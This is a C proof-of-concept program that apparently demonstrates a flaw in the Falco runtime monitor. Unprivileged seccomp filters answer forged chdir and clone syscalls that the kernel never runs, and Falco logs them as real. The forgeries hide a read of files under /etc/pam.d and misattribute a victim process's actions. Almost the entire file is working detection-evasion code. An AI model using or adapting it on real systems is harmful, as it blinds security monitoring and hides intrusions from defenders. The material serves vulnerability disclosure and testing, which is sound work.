/* poc1_seccomp.c - a syscall answered by the caller's own seccomp filter is never executed by the
 * kernel, but Falco records it as executed, with the result the filter chose.
 * Build: gcc -O1 -pthread -o poc1 poc1_seccomp.c
 *
 *   poc1 control <file>        chdir("/etc/pam.d"); open("<file>")                          (control)
 *   poc1 chdir   <file>        chdir("/etc/pam.d"); forged chdir("/tmp") = 0; open("<file>")
 *   poc1 victim  <path>        wait for SIGUSR1, then open("<path>")       (the process that gets rewritten)
 *   poc1 forge   <pid> <comm>  set own name to <comm>; forged clone() = <pid>
 *
 * A forged call carries a marker in its 6th argument (chdir and clone do not use it). The filter
 * answers only the named syscall, and only when it carries the marker, so every other syscall of
 * the program runs normally.
 */
#include "poc.h"
#include <errno.h>
#include <linux/filter.h>
#include <linux/seccomp.h>
#include <pthread.h>
#include <signal.h>
#include <stddef.h>
#include <stdlib.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/syscall.h>

#define MARK_LO 0x464f5247u
#define MARK_HI 0x50524f4fu
#define MARK (((unsigned long)MARK_HI << 32) | MARK_LO)

/* Install a filter: syscall number `nr` with MARK in its 6th argument gets `action`, everything
 * else is allowed. Returns what seccomp() returned (the notification fd when action is
 * SECCOMP_RET_USER_NOTIF). */
static int install_filter(unsigned int nr, unsigned int action) {
	struct sock_filter f[] = {
	        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
	        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, nr, 0, 5),
	        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, args[5])),
	        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, MARK_LO, 0, 3),
	        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, args[5]) + 4),
	        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, MARK_HI, 0, 1),
	        BPF_STMT(BPF_RET | BPF_K, action),
	        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
	};
	struct sock_fprog prog = {sizeof f / sizeof f[0], f};
	/* no privilege is needed to install a filter once no_new_privs is set */
	prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);
	long r = syscall(SYS_seccomp,
	                 SECCOMP_SET_MODE_FILTER,
	                 action == SECCOMP_RET_USER_NOTIF ? SECCOMP_FILTER_FLAG_NEW_LISTENER : 0,
	                 &prog);
	if(r < 0) {
		perror("seccomp");
		exit(1);
	}
	return (int)r;
}

/* Thread that answers the notification: the "return value" is whatever the caller put in argument 5. */
static void *answer(void *arg) {
	int listener = (int)(long)arg;
	for(;;) {
		struct seccomp_notif req;
		struct seccomp_notif_resp resp;
		memset(&req, 0, sizeof req);
		memset(&resp, 0, sizeof resp);
		if(ioctl(listener, SECCOMP_IOCTL_NOTIF_RECV, &req) < 0) {
			if(errno == EINTR) {
				continue;
			}
			return NULL;
		}
		resp.id = req.id;
		resp.val = (long)req.data.args[4];
		ioctl(listener, SECCOMP_IOCTL_NOTIF_SEND, &resp);
	}
}

int main(int argc, char **argv) {
	if(argc < 3) {
		fprintf(stderr, "usage: see the comment at the top of the source\n");
		return 2;
	}
	const char *mode = argv[1];

	if(!strcmp(mode, "control") || !strcmp(mode, "chdir")) {
		if(chdir("/etc/pam.d") < 0) {
			perror("chdir");
			return 1;
		}
		if(!strcmp(mode, "chdir")) {
			install_filter(SYS_chdir, SECCOMP_RET_ERRNO | 0); /* "fail with errno 0" = return 0 */
			long r = syscall(SYS_chdir, "/tmp", 0, 0, 0, 0, MARK);
			printf("KERNEL forged   pid=%d chdir(\"/tmp\") returned %ld; the call was not executed\n", getpid(), r);
		}
		report(mode, argv[2], open(argv[2], O_RDONLY));
		return 0;
	}

	if(!strcmp(mode, "victim")) {
		sigset_t set;
		int sig;
		sigemptyset(&set);
		sigaddset(&set, SIGUSR1);
		sigprocmask(SIG_BLOCK, &set, NULL);
		printf("KERNEL victim   pid=%d uid=%d started, waiting\n", getpid(), getuid());
		fflush(stdout);
		sigwait(&set, &sig);
		report("victim", argv[2], open(argv[2], O_RDONLY));
		return 0;
	}

	if(!strcmp(mode, "forge") && argc > 3) {
		long target = atol(argv[2]);
		pthread_t t;
		prctl(PR_SET_NAME, argv[3]);
		int listener = install_filter(SYS_clone, SECCOMP_RET_USER_NOTIF);
		pthread_create(&t, NULL, answer, (void *)(long)listener);
		/* clone(flags=SIGCHLD, stack=0, ptid=0, ctid=0, tls=<target pid, unused carrier>), marker in arg 6 */
		long r = syscall(SYS_clone, SIGCHLD, 0, 0, 0, target, MARK);
		printf("KERNEL forged   pid=%d uid=%d clone() returned %ld; no process was created\n", getpid(), getuid(), r);
		return 0;
	}
	return 2;
}
